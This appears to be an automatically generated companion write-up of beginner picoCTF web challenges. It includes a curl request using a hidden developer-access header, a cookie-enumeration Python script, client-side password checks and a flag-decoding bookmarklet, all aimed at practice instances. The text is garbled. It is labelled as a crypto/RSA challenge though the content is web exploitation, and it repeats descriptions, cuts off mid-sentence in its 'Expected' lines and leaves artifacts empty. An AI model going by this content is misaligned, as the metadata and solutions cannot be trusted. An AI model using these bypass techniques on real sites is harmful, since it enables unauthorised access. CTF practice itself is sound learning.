# PicoCTF Notebook Writeups

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-148341B360B7E288`
> Repository: patorsiang/ctf-writeups
> Original path: practice/picogym/unsorted-artifacts/README.md
> Source: https://github.com/patorsiang/ctf-writeups/blob/035b7b41773f74bca12eb1cda7b3facfa567966b/practice/picogym/unsorted-artifacts/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** picoGym
**Difficulty:** 

## Description

Platform: picoGym Category: Mixed Difficulty: Beginner to Easy Status: In progress Main Writeup: main.ipynb Files: PDFs, disk image, packet capture, images, logs, notebook, and extracted home directory Skills Learned: Web inspection, basic crypto, reverse engineering, pwn, forensics triage

## Concept

Platform: picoGym Category: Mixed Difficulty: Beginner to Easy Status: In progress Main Writeup: main.ipynb Files: PDFs, disk image, packet capture, images, logs, notebook, and extracted home directory Skills Learned: Web inspection, basic crypto, reverse engineering, pwn, forensics triage

## Objective

Reproduce the documented solution for PicoCTF Notebook Writeups and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Crack the Gate 1
- Bookmarklet
- Local Authority
- Includes

## Tools

burpsuite, curl, netcat, python, pwntools, strings, file, exiftool, steghide, zsteg, wireshark, hashcat, john, cyberchef

## Phases

### analysis: Crack the Gate 1

AUTHOR: YAHAYA MEDDY Description We’re in the middle of an investigation. One of our persons of interest, ctf player, is believed to be hiding sensitive data inside a restricted web portal. We’ve uncovered the email address he uses to log in: . Unfortunately, we don’t know the password, and the usual guessing techniques haven’t worked. But something feels off... it’s almost like the developer left a secret way in. Can you figure it out? The website is running here. Can you try to log in? hint: D

```bash
curl -s -X POST "" \
  -H "Content-Type: application/json" \
  -H "X-Dev-Access: yes" \
  -d '{"email":"","password":"anything"}' | jq -r .flag
```

### analysis: Bookmarklet

AUTHOR: JEFFERY JOHN Description Why search for the flag when I can make a bookmarklet to print it for me? Additional details will be available after launching your challenge instance. hint: A bookmarklet is a bookmark that runs JavaScript instead of loading a webpage. What happens when you click a bookmarklet? Web browsers have other ways to run JavaScript too. Solution: Place following these on Devtool console flag: <REDACTED_FLAG>

```js
javascript:(function() {
            var encryptedFlag = "àÒÆÞ¦È¬ëÙ£ÖÓÚåÛÑ¢ÕÓË¨ËÓ§Èí";
            var key = "picoctf";
            var decryptedFlag = "";
            for (var i = 0; i < encryptedFlag.length; i++) {
                decryptedFlag += String.fromCharCode((encryptedFlag.charCodeAt(i) - key.charCodeAt(i % key.length) + 256) % 256);
            }
            alert(decryptedFlag);
        })();
```

### analysis: Local Authority

AUTHOR: LT 'SYREAL' JONES Description Can you get the flag? Additional details will be available after launching your challenge instance. hint: How is the password checked on this website? Solution: look in the sources, secure.js flag: <REDACTED_FLAG>

```js
function checkPassword(username, password)
{
  if( username === 'admin' && password === 'strongPassword098765' )
  {
    return true;
  }
  else
  {
    return false;
  }
}
```

### analysis: Includes

AUTHOR: LT 'SYREAL' JONES Description Can you get the flag? Additional details will be available after launching your challenge instance. hint: Is there more code than what the inspector initially shows? Solution: in style.css in script.js flag: <REDACTED_FLAG>

Documented artifact:
/*  <REDACTED_FLAG>

**Expected:** shows? Solution: in style.

### analysis: Includes (command 2)

AUTHOR: LT 'SYREAL' JONES Description Can you get the flag? Additional details will be available after launching your challenge instance. hint: Is there more code than what the inspector initially shows? Solution: in style.css in script.js flag: <REDACTED_FLAG>

```js
//  f7w_2of2_df589022}
```

**Expected:** shows? Solution: in style.

### analysis: Cookies

AUTHOR: MADSTACKS Description Who doesn't love cookies? Try to figure out the best one. Solution: 1. observe cookie in the web 2. it started with name=-1 3. send the search by using the keyword in placeholder, snickerdoodle 4. it change name to 0 and the text in document is I love snickerdoodle cookies! 5. try to different numbers like 1-20

```python
import requests
import re

url = "http://mercury.picoctf.net:64944/check"
session = requests.Session()

for i in range(0, 101):               # try 0..100 to be safe
    headers = {"Cookie": f"name={i};"}
    r = session.get(url, headers=headers, timeout=5)
    text = r.text

    # search for picoCTF flag
    m = re.search(r"(picoCTF\{[^\}]+\})", text)
    if m:
        print(f"Found flag with name={i}: {m.group(1)}")
        break

    # otherwise print the bold sentence (if present) to see progress
    m2 = re.search(r"(.*?)", text, re.S|re.I)
    msg = m2.group(1).strip() if m2 else "(no  found)"
    print(f"name={i} -> {msg}")
else:
    print("Tried 0..100 and didn't find a flag.")
```

### analysis: Scavenger Hunt

AUTHOR: MADSTACKS Description There is some interesting information hidden around this site http://mercury.picoctf.net:55079/. Can you find it? hint: You should have enough hints to find the files, don't run a brute forcer. Solution: index.html flag: <REDACTED_FLAG>

Documented artifact:

**Expected:** # Part 3: t_0f_pl4c
# I think this is an apache server... can you Access the next flag?
...
# Part 4: 3s_2_lO0k
...
Congrats! You completed the scavenger hunt. Part 5: _74cceb07}

### analysis: Scavenger Hunt (command 2)

AUTHOR: MADSTACKS Description There is some interesting information hidden around this site http://mercury.picoctf.net:55079/. Can you find it? hint: You should have enough hints to find the files, don't run a brute forcer. Solution: index.html flag: <REDACTED_FLAG>

Documented artifact:
/* CSS makes the page look nice, and yes, it also has part of the flag. Here's part 2: h4ts_4_l0 */

**Expected:** # Part 3: t_0f_pl4c
# I think this is an apache server... can you Access the next flag?
...
# Part 4: 3s_2_lO0k
...
Congrats! You completed the scavenger hunt. Part 5: _74cceb07}

### analysis: Scavenger Hunt (command 3)

AUTHOR: MADSTACKS Description There is some interesting information hidden around this site http://mercury.picoctf.net:55079/. Can you find it? hint: You should have enough hints to find the files, don't run a brute forcer. Solution: index.html flag: <REDACTED_FLAG>

```js
/* How can I keep Google from indexing my website? */
```

**Expected:** # Part 3: t_0f_pl4c
# I think this is an apache server... can you Access the next flag?
...
# Part 4: 3s_2_lO0k
...
Congrats! You completed the scavenger hunt. Part 5: _74cceb07}

### analysis: GET aHEAD

AUTHOR: MADSTACKS Description Find the flag being held on this server to get ahead of the competition http://mercury.picoctf.net:21939/ hint: Maybe you have more than 2 choices Check out tools like Burpsuite to modify your requests and look at the responses solution: flag: <REDACTED_FLAG>

```python
!curl -v -X HEAD http://mercury.picoctf.net:21939/
```

### analysis: dont-use-client-side

AUTHOR: ALEX FULTON/DANNY Description Can you break into this super secure portal? https://jupiter.challenges.picoctf.org/problem/17682/ (link) or http://jupiter.challenges.picoctf.org:17682 hint: Never trust the client solution: flag: <REDACTED_FLAG>

Documented artifact:

Secure Login Portal

  function verify() {
    checkpass = document.getElementById("pass").value;
    split = 4;
    if (checkpass.substring(0, split) == 'pico') {
      if (checkpass.substring(split*6, split*7) == '706c') {
        if (checkpass.substring(split, split*2) == '<REDACTED_FLAG>') {
         if (checkpass.substring(split*4, split*5) == 'ts_p') {
          if (checkpass.substring(split*3, split*4) == 'lien') {
            if (checkpass.substring(split*5, split*6) == 'lz_b') {
              if (checkpass.substring(split*2, split*3) == 'no_c') {
                if (checkpass.substring(split*7, split*8) == '5}') {
                  alert("Password Verified")
                  }
                }
              }
      
            }
          }
        }
      }
    }
    else {
      alert("Incorrect password");
    }
    
  }

This is the secure log

### analysis: Insp3ct0r

UTHOR: ZARATEC/DANNY Description Kishor Balan tipped us off that the following code may need inspection: https://jupiter.challenges.picoctf.org/problem/44924/ (link) or http://jupiter.challenges.picoctf.org:44924 hint: How do you inspect web code on a browser? There's 3 parts Solution: inspect the website and got html flag: <REDACTED_FLAG>

Documented artifact:

## Source

- Repository: `patorsiang/ctf-writeups`
- Path: `practice/picogym/unsorted-artifacts/README.md`
- Commit: `035b7b41773f74bca12eb1cda7b3facfa567966b`
- URL: https://github.com/patorsiang/ctf-writeups/blob/035b7b41773f74bca12eb1cda7b3facfa567966b/practice/picogym/unsorted-artifacts/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
